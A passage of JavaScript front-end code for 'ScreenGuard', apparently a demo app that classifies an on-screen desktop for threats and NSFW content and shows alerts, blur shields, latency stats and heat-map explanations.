    const box = this.$('.g-people-body');
    if (!box) return;
    this.$('.g-me').textContent = net.me ? `you: ${net.me.email}` : 'not signed in';
    if (!net.me) {
      box.innerHTML = `<div class="g-signin"><input class="g-name" maxlength="40" placeholder="Your name" value="${esc(rememberedName() || '')}"><button class="g-btn small primary g-signin-b">${icon('log-in', 14)}Sign in</button></div>`;
      const go = () => { const n = $('.g-name', box).value.trim(); if (n) net.join(n); };
      $('.g-signin-b', box).addEventListener('click', go);
      $('.g-name', box).addEventListener('keydown', (e) => { if (e.key === 'Enter') go(); });
      return;
    }
    const others = net.others();
    box.innerHTML = (others.length ? others.map((u) => `<div class="g-person ${u.online ? 'on' : ''}"><span class="g-person-av">${avatarHTML(u.name)}<i></i></span>
        <div><b>${esc(u.name)}</b><small>${esc(u.email)} · ${u.online ? 'online' : 'offline'}</small></div>
        <button class="g-icbtn" data-chat="${esc(u.handle)}" title="Chat">${icon('message-circle', 16)}</button><button class="g-icbtn" data-mail="${esc(u.email)}" title="Email">${icon('mail', 16)}</button></div>`).join('')
      : `<div class="g-alone">${icon('user-plus', 18)}<span>No one else has signed in yet. Add a second person, or have someone on your network open this lab.</span></div>`) +
      `<button class="g-btn small g-second">${icon('user-plus', 14)}Add a second person</button>`;
    $$('[data-chat]', box).forEach((b) => b.addEventListener('click', () => this.os.open('chat').openLive(b.dataset.chat)));
    $$('[data-mail]', box).forEach((b) => b.addEventListener('click', () => this.os.open('mail').compose({ to: b.dataset.mail })));
    $('.g-second', box).addEventListener('click', () => this.openSecondPerson());
  }

  /** Open the desktop of another person in a new tab, signed in with a different name. */
  openSecondPerson() {
    const taken = new Set([net.me?.name, net.name, ...net.users.filter((u) => u.online).map((u) => u.name)]);
    const name = PEOPLE.find((p) => !taken.has(p)) || `Guest ${Math.floor(100 + Math.random() * 900)}`;
    const q = new URLSearchParams({ user: name });
    if (this.params.get('text')) q.set('text', this.params.get('text'));
    window.open(`${location.pathname}?${q}`, '_blank');
  }

  /** Put an example message in the Chatter compose box of a conversation with another person. */
  tryMessage(t) {
    if (!net.me) { this.toast({ level: 'info', icon: 'log-in', title: 'Sign in first', text: 'Sign in with a name in the Two-person lab card.' }); return; }
    const to = net.others().find((u) => u.online) || net.others()[0];
    if (!to) { this.toast({ level: 'info', icon: 'user-plus', title: 'No one to message yet', text: 'Add a second person first: they get their own desktop and their own ScreenGuard.' }); return; }
    const chat = this.os.open('chat');
    chat.openLive(to.handle);
    chat.draft(t.text, t.file);
  }

  _renderNsfw(r) {
    const n = r.nsfw || {};
    const box = this.$('.g-nsfw');
    if (!n.available) {
      box.classList.add('na');
      this.$('.g-nsfw-sub').innerHTML = `NSFW expert not installed on the server: <code>pip install nudenet</code>`;
      return;
    }
    box.classList.remove('na');
    for (const s of $$('.g-seg > div', box)) {
      const v = n.probs[s.dataset.k] || 0;
      s.style.flexGrow = String(0.08 + v);
      $('span', s).textContent = pct(v);
      s.classList.toggle('top', s.dataset.k === n.label);
    }
    const regions = n.regions || [];
    this.$('.g-nsfw-sub').innerHTML = `${icon(NSFW[n.label].icon, 13)}<b style="color:${NSFW[n.label].color}">${NSFW[n.label].name}</b> · ${regions.length ? `${regions.length} sensitive region${regions.length > 1 ? 's' : ''} found` : 'no sensitive regions'} · full frame + 6 tiles`;
    const rail = $('.g-rail-nsfw', this.root);
    rail.innerHTML = icon(n.label === 'safe' ? 'eye' : 'eye-off', 20);
    rail.style.color = NSFW[n.label].color;
  }

  _renderModel(r) {
    if (r.analyzed && r.model_input) {
      const img = $('.g-input img', this.root);
      img.src = r.model_input;
      img.hidden = false;
      $('.g-input span', this.root).hidden = true;
      this.$('.g-in-size').textContent = `${r.frame_size.join('×')} → ${(this.info?.img_size || []).slice().reverse().join('×')}`;
      this.$('.g-ocr').textContent = r.text_preview || '(no text found)';
      this.$('.g-text-src').textContent = r.text_source === 'dom' ? 'accessibility text' : `${r.text_source} OCR · ${r.ocr.chars} chars`;
      const L = r.latency_ms;
      const parts = LAT.filter(([k]) => L[k] != null);
      const tot = parts.reduce((s, [k]) => s + L[k], 0) || 1;
      this.$('.g-latbar').innerHTML = parts.map(([k, n, c]) => `<i title="${n} ${ms(L[k])}" style="flex-grow:${L[k] / tot};background:${c}"></i>`).join('');
      for (const s of $$('.g-latlegend span', this.root)) $('b', s).textContent = L[s.dataset.k] != null ? ms(L[s.dataset.k]) : '–';
      this.$('.g-lat-total').textContent = ms(r.server_ms);
    }
    const s = r.stats;
    const agree = s.judged ? s.agree / s.judged : null;
    this.$('.g-stats').innerHTML = [
      ['Frames received', s.frames], ['Analysed (changed)', s.analyzed], ['Skipped (unchanged)', s.frames - s.analyzed],
      ['Dropped (busy)', r.dropped || 0], ['Activity agrees with window', agree == null ? '–' : `${pct(agree)} of ${s.judged}`], ['Alerts raised', this.alertLog.filter((a) => a.status === 'raised').length],
    ].map(([k, v]) => `<div><span>${k}</span><b>${v}</b></div>`).join('');
  }

  _renderTimeline() {
    const now = Date.now(), span = WINDOW_S * 1000;
    const segs = this.timeline.map((e, i) => {
      const t0 = Math.max(e.t, now - span), t1 = this.timeline[i + 1]?.t ?? now;
      return { e, l: ((t0 - (now - span)) / span) * 100, w: Math.max(0, ((t1 - t0) / span) * 100) };
    }).filter((s) => s.w > 0);
    this.$('.g-tl-act').innerHTML = segs.map(({ e, l, w }) => `<i title="${ACT[e.act].name}" style="left:${l}%;width:${w}%;background:${ACT[e.act].color}"></i>`).join('');
    this.$('.g-tl-safe').innerHTML = segs.map(({ e, l, w }) => {
      const bad = e.thr !== 'benign' && e.risk >= 0.5, nsfw = e.nsfw !== 'safe';
      const c = bad ? THREAT[e.thr].color : nsfw ? NSFW[e.nsfw].color : '#1f9d55';
      return `<i title="${bad ? THREAT[e.thr].name : nsfw ? NSFW[e.nsfw].name : 'Safe'}" style="left:${l}%;width:${w}%;background:${c}"></i>`;
    }).join('');
  }

  _level(r) {
    const th = r.threat, n = r.nsfw || {};
    let lvl = 'safe';
    if ((th.label !== 'benign' && th.risk >= 0.4) || (n.available && n.label === 'suggestive')) lvl = 'warn';
    if ((th.label !== 'benign' && th.risk >= 0.7) || (n.available && n.label === 'explicit')) lvl = 'danger';
    this.monitor.dataset.level = this.running ? lvl : '';
  }

  // ------------------------------------------------------------------ alerts
  _onAlert(a, r) {
    const entry = { ...a, at: Date.now(), app: this.os.focused() };
    this.alertLog.unshift(entry);
    this.unseen = (this.unseen || 0) + (a.status === 'raised' ? 1 : 0);
    this._badge();
    this._renderAlerts();
    if (a.status !== 'raised') return;
    if (a.kind === 'threat') {
      const m = THREAT[a.label] || THREAT.phishing;
      const mp = r.threat.model_probs[a.label] || 0, rp = (r.threat.rule_evidence || {})[a.label] || 0, dec = r.decision || this.decision;
      const src = dec === 'model' ? `Neural network ${pct(mp)} · rules off` : dec === 'rules' ? `Rules ${pct(rp)} · network off` : `Neural network ${pct(mp)} · rules ${pct(rp)}`;
      this.toast({ level: 'danger', icon: m.icon, color: m.color, title: `${m.name} detected`, text: (a.reasons || [])[0] || m.tip, sub: src, score: a.score });
    } else if (a.kind === 'nsfw') {
      const m = NSFW[a.label] || NSFW.explicit;
      this.toast({ level: a.label === 'explicit' ? 'danger' : 'warn', icon: m.icon, color: m.color, title: `${m.name} content on screen`, text: 'Sensitive imagery was blurred by ScreenGuard.', score: a.score });
    }
    this.emit('alert', entry);
  }

  _badge() {
    const b = $('.g-tabs .g-badge', this.root);
    b.hidden = !this.unseen;
    b.textContent = this.unseen;
  }

  _renderAlerts() {
    const box = this.$('.g-alerts');
    box.innerHTML = this.alertLog.slice(0, 80).map((a) => {
      const m = (a.kind === 'threat' ? THREAT : NSFW)[a.label] || { name: a.label, icon: 'triangle-alert', color: '#f59e0b' };
      const raised = a.status === 'raised';
      return `<div class="g-alert ${raised ? '' : 'cleared'}" style="--c:${m.color}">
        <span class="g-alert-ic">${icon(raised ? m.icon : 'circle-check', 16)}</span>
        <div><b>${raised ? `${m.name}` : `${m.name} cleared`}</b><small>${hhmmss(a.at)} · ${a.app ? esc(APPS[a.app].name) : 'Desktop'} · ${a.kind === 'threat' ? 'risk' : 'score'} ${pct(a.score)}</small>
        ${raised && a.reasons?.length ? `<p>${esc(a.reasons[0])}</p>` : ''}</div></div>`;
    }).join('') || box.innerHTML;
  }

  toast({ level = 'info', icon: ic = 'info', color, title, text, sub, score }) {
    let stack = $('.g-toasts', this.overlays);
    if (!stack) { stack = el('<div class="g-toasts"></div>'); this.overlays.appendChild(stack); }
    const r = this.monitor.getBoundingClientRect();
    stack.style.left = `${r.right - 18}px`;
    stack.style.top = `${r.top + 44}px`;
    const t = el(`<div class="g-toast ${level}" style="--c:${color || '#38bdf8'}"><span class="g-toast-ic">${icon(ic, 20)}</span>
      <div><b>${esc(title)}</b>${text ? `<p>${esc(text)}</p>` : ''}${sub ? `<small>${icon('brain', 11)}${esc(sub)}</small>` : ''}</div>${score != null ? `<span class="g-toast-score">${pct(score)}</span>` : ''}
      <button class="g-icbtn" aria-label="Dismiss">${icon('x', 14)}</button></div>`);
    $('button', t).addEventListener('click', () => close());
    stack.prepend(t);
    while (stack.children.length > 3) stack.lastChild.remove();
    const close = () => { t.classList.add('out'); setTimeout(() => t.remove(), 300); };
    setTimeout(close, level === 'info' ? 4500 : 7000);
  }

  // ------------------------------------------------------------------ NSFW shield
  _shieldFromResult(r) {
    const n = r.nsfw;
    if (!n?.available || !r.analyzed) return;
    const app = this.os.focused();
    if (this.shieldDismissed && this.shieldDismissed === app) return;
    const explicit = n.label === 'explicit';
    const suggestive = !explicit && n.label === 'suggestive';
    if (!explicit && !suggestive) return;  // latched: a safe frame never removes a shield, a desktop change does
    if (this.shield?.kind === 'explicit' && suggestive) return;
    this.showShield(explicit ? 'explicit' : 'suggestive', n.regions || [], app);
  }

  showShield(kind, regions, app) {
    this.clearShield(true);
    const d = this.desktop.getBoundingClientRect();
    const layer = el(`<div class="g-shield-layer ${kind}"></div>`);
    const winEl = app ? this.os.wins.get(app)?.el : null;
    const place = (n, x0, y0, x1, y1) => Object.assign(n.style, { left: `${x0}px`, top: `${y0}px`, width: `${x1 - x0}px`, height: `${y1 - y0}px` });
    if (kind === 'explicit' || !regions.length) {
      const w = winEl ? winEl.getBoundingClientRect() : d;
      const cover = el(`<div class="g-shield"><div class="g-shield-msg">${icon(kind === 'explicit' ? 'image-off' : 'eye-off', 30)}
        <b>${kind === 'explicit' ? 'Explicit content hidden' : 'Sensitive content hidden'}</b><span>ScreenGuard blurred this window.</span>
        <button class="g-btn small">${icon('eye', 14)}Show anyway</button></div></div>`);
      place(cover, w.left, w.top + 38, w.right, w.bottom);
      $('button', cover).addEventListener('click', () => { this.shieldDismissed = app; this.clearShield(); });
      layer.appendChild(cover);
    }
    for (const g of regions) {
      const [x0, y0, x1, y1] = g.box, px = (x1 - x0) * 0.15, py = (y1 - y0) * 0.15;
      const box = el(`<div class="g-blur ${g.category}"><span>${g.category}</span></div>`);
      place(box, d.left + (x0 - px) * d.width, d.top + (y0 - py) * d.height, d.left + (x1 + px) * d.width, d.top + (y1 + py) * d.height);
      layer.appendChild(box);
    }
    this.overlays.appendChild(layer);
    this.shield = { kind, app, el: layer };
  }

  clearShield(silent) {
    if (!this.shield) return;
    this.shield.el.remove();
    this.shield = null;
  }

  _onDesktopChange(e) {
    if (e.type === 'focus' && e.app !== this.shieldDismissed) this.shieldDismissed = null;
    if (this.shield && (e.type !== 'state' || e.app === this.shield.app)) this.clearShield();
  }

  // ------------------------------------------------------------------ actions
  scenario(id, opts = {}) {
    const s = SCENARIOS.find((x) => x.id === id);
    if (!s) return null;
    const inst = this.os.open(s.app, s.state(), opts);
    this.emit('scenario', s);
    return inst;
  }

  explain() {
    if (!this.last) return;
    this._send({ type: 'explain', task: this.last.threat.label === 'benign' ? 'activity' : 'threat' });
    const occl = this.info?.explain_method === 'occlusion';
    this.toast({ level: 'info', icon: 'wand-sparkles', title: occl ? 'Computing the heat map…' : 'Computing Grad-CAM…',
      text: occl ? 'Hiding one part of the screen at a time to see which parts the decision depends on.' : 'Back-propagating the decision through the vision branch.' });
  }

  _showExplain(m) {
    if (m.error) { this.toast({ level: 'info', title: 'Explanation unavailable', text: m.error }); return; }
    const meta = (m.task === 'threat' ? THREAT : ACT)[m.label] || { name: m.label };
    const modal = el(`<div class="g-modal"><div class="g-modal-card"><header><b>${icon('wand-sparkles', 16)}Why “${esc(meta.name)}”?</b><button class="g-icbtn">${icon('x', 16)}</button></header>
      ${m.method === 'occlusion'
        ? `<img src="${m.overlay}" alt="Occlusion heat-map"><p>Occlusion heat-map for the <b>${m.task}</b> head: hiding a warm area lowers the network's confidence the most. The words are the ones whose removal lowers it the most.</p>`
        : `<img src="${m.overlay}" alt="Grad-CAM heat-map"><p>Grad-CAM heat-map of the vision branch for the <b>${m.task}</b> head: warm areas pushed the decision the most.</p>`}
      ${m.top_words?.length ? `<div class="g-words">${m.top_words.map((w) => `<span>${esc(Array.isArray(w) ? w[0] : w)}</span>`).join('')}</div>` : ''}</div></div>`);
    const onKey = (e) => { if (e.key === 'Escape') close(); };
    const close = () => { modal.remove(); document.removeEventListener('keydown', onKey); };
    document.addEventListener('keydown', onKey);
    $('button', modal).addEventListener('click', close);
    modal.addEventListener('click', (e) => { if (e.target === modal) close(); });
    this.overlays.appendChild(modal);
  }

  async tour() {
    this._closeWelcome();
    if (!this.running && this.connected) await this.start(this.capture.mode || this.params.get('capture') || (Capture.tabCaptureSupported() ? 'tab' : 'dom'));
    const { startTour } = await import('./tour.js');
    startTour(this);
  }

  /** Resolve after ``n`` analysed results arrive (or the timeout passes). */
  waitResults(n = 1, timeout = 8000) {
    return new Promise((resolve) => {
      let k = 0, last = null;
      const off = this.on('result', (r) => { if (r.analyzed) { k += 1; last = r; } if (k >= n) { off(); clearTimeout(t); resolve(last); } });
      const t = setTimeout(() => { off(); resolve(last || this.last); }, timeout);
    });
  }
}

export function startGuard(os, api) {
  const g = new Guard(os, api);
  window.ScreenGuard = g;
  return g;
}
